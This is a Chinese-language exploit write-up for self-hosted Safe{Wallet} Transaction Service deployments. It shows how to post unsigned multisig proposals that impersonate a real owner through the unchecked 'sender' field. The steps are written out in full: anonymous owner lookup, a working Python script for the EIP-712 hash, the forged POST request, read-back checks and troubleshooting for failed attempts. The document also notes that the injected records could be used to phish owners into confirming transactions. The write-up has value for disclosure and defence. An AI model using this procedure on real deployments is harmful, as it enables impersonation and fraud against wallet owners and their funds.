# 自托管 Safe Transaction Service 未认证写多签提案（sender 冒充 owner）

## 适用面与前置

- 目标是自托管 Safe{Wallet} 的 Transaction Service（主机名通常 `safe.<域名>`，路由前缀 `/txs/api/v1`），旁边通常有 Client Gateway `/cgw/v1`。
- 匿名可达，无需账号 / Cookie / Authorization / CSRF。
- 只需知道目标 Safe 地址；owner 列表可匿名读取，因此可挑任一真实 owner 作为 `sender` 去冒充。
- 服务端（Django/DRF）对“谁提的案”只信任客户端自报的 `sender`：唯一校验是 `sender ∈ owners ∪ delegates`；不校验签名、会话或 CSRF。

## 步骤 1：匿名取 Safe 配置与 owner

```http
GET /txs/api/v1/safes/<SAFE>/ HTTP/1.1
Host: safe.<域名>
```

```json
{"address":"0x…","nonce":"1","threshold":2,
 "owners":["0x…","0x…","0x…"],"masterCopy":"0x…","version":"1.4.1+L2"}
```

正常部署应当 401/403；这里是 200 且带业务字段，即为未授权读。

## 步骤 2：本地算 SafeTx EIP-712 hash

服务端会按自身 `chainId` + `verifyingContract=<SAFE>` 复算 `safeTxHash`，并与请求里的 `contractTransactionHash` 比对，写错会被 422 拒。`chainId` 从 `/txs/api/v1/chains/` 或 CGW 路径取（本次部署为 173）。

依赖：`pip install eth-utils eth-abi`

```python
import sys
from eth_utils import keccak, to_bytes, to_checksum_address
from eth_abi import encode

SAFE_TX_TYPEHASH = keccak(text='SafeTx(address to,uint256 value,bytes data,uint8 operation,uint256 safeTxGas,uint256 baseGas,uint256 gasPrice,address gasToken,address refundReceiver,uint256 nonce)')
DOMAIN_TYPEHASH = keccak(text='EIP712Domain(uint256 chainId,address verifyingContract)')
ZERO = '0x0000000000000000000000000000000000000000'

def safe_tx_hash(cid, safe, to, value, data, operation, safeTxGas, baseGas,
                 gasPrice, gasToken, refundReceiver, nonce):
    data_b = to_bytes(hexstr=data) if data else b''
    struct = encode(
        ['bytes32','address','uint256','bytes32','uint8','uint256','uint256','uint256','address','address','uint256'],
        [SAFE_TX_TYPEHASH, to_checksum_address(to), int(value), keccak(data_b), int(operation),
         int(safeTxGas), int(baseGas), int(gasPrice), to_checksum_address(gasToken),
         to_checksum_address(refundReceiver), int(nonce)])
    domain = keccak(encode(['bytes32','uint256','address'],
                           [DOMAIN_TYPEHASH, cid, to_checksum_address(safe)]))
    return keccak(b'\x19\x01' + domain + keccak(struct))

if __name__ == '__main__':
    safe, to, nonce, cid = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4])
    print('0x' + safe_tx_hash(cid, safe, to, "0", None, 0, 0, 0, 0, ZERO, ZERO, nonce).hex())
```

```bash
python safe_tx_hash.py <SAFE> <TO> <NONCE> <CHAIN_ID>
```

## 步骤 3：无签名写入 pending 提案（关键一步）

```http
POST /txs/api/v1/safes/<SAFE>/multisig-transactions/ HTTP/1.1
Host: safe.<域名>
Content-Type: application/json

{"to":"<TO>","value":"0","data":null,"operation":0,
 "safeTxGas":0,"baseGas":0,"gasPrice":"0",
 "gasToken":"0x0000000000000000000000000000000000000000",
 "refundReceiver":"0x0000000000000000000000000000000000000000",
 "nonce":<NONCE>,
 "contractTransactionHash":"0x<HASH>",
 "sender":"<REAL_OWNER>"}
```

判据：`HTTP 201 Created`、`Content-Length: 0`。注意 body 里**完全没有 `signature` 字段**。

## 步骤 4：回读确认真的落库

```http
GET /txs/api/v1/multisig-transactions/<HASH>/ HTTP/1.1
Host: safe.<域名>
```

```json
{"safe":"<SAFE>","to":"<TO>","value":"0","data":null,"nonce":<NONCE>,
 "executionDate":null,"transactionHash":null,"safeTxHash":"0x<HASH>",
 "proposer":"<REAL_OWNER>","isExecuted":false,
 "confirmationsRequired":2,"confirmations":[],"trusted":false}
```

`proposer` 就是被冒充的那个 owner，`confirmations=[]`。

## 步骤 5：Client Gateway 按正常待确认交易渲染

```http
GET /cgw/v1/chains/<CHAIN_ID>/transactions/multisig_<SAFE>_<HASH> HTTP/1.1
Host: safe.<域名>
```

```json
{"txStatus":"AWAITING_CONFIRMATIONS",
 "detailedExecutionInfo":{"nonce":3,"confirmationsRequired":2,"confirmations":[],
   "safeTxHash":"0x<HASH>","proposer":{"value":"<REAL_OWNER>"},"trusted":false}}
```

## 判据

`3) 201` + `4) 回读 proposer/confirmations` + `5) CGW 以 AWAITING_CONFIRMATIONS 渲染`，三者同时满足才算“未认证注入成立”。只有 201 不回读可能是异步/幂等假象。

## 阴性对照（本次实测）

| 尝试 | 结果 |
|---|---|
| `sender` 换成非 owner 地址 | 422 `{"nonFieldErrors":["Sender=0x… is not an owner or delegate. Current owners=[…]. Delegates=set()"]}` |
| 重提已执行的 nonce / 已执行交易 | 422 already executed |
| 往 confirmation 写接口贴伪造签名 | 被拒（422） |
| DELETE 该提案 | 同样要求有效 owner 签名，未通过 |

→ 该事务服务唯一被实测接受的非法写入就是“无签名 POST 提案”。

## 影响与上限

- 可把任意 `to/value/data/nonce` 的待签交易塞进平台事务库，`proposer` 显示为被冒充的真实 owner；Safe Web UI / CGW 会当正常待确认交易渲染。
- 可作对多签 owner 的社工/钓鱼：诱导其在 UI 里确认一条“看起来是同事发起”的交易。
- 记录 `trusted=false`，默认队列/信任列表不展示；且没有真实 owner 签名无法上链执行，因此不是直接资金控制，定为 medium。
- 写入会真实落生产库，验证 1 条即止，不要批量污染。

## 失败常见原因

1. **404 / 405**：URL 少了结尾斜杠（DRF 严格），或前缀不是 `/txs/api/v1`。
2. **422 “Sender=… is not an owner or delegate”**：`sender` 不在该 Safe 的 owners 里；先 `GET /safes/<SAFE>/` 取真实列表。
3. **422 hash 不匹配**：`chainId` / `verifyingContract` / `nonce` / `value` / `data` / `operation` 任一不一致；重新按步骤 2 计算。
4. **422 already executed / nonce 过低**：用 `GET /safes/<SAFE>/` 的最新 `nonce`。
5. **401 / 403**：打到了官方 hosted Safe（`app.safe.global`），或该自托管部署真的开了鉴权；默认部署常不开启。
6. **201 但在列表里看不到**：记录 `trusted=false`，默认列表会过滤；直接按 hash 读详情或走 CGW 详情确认存在。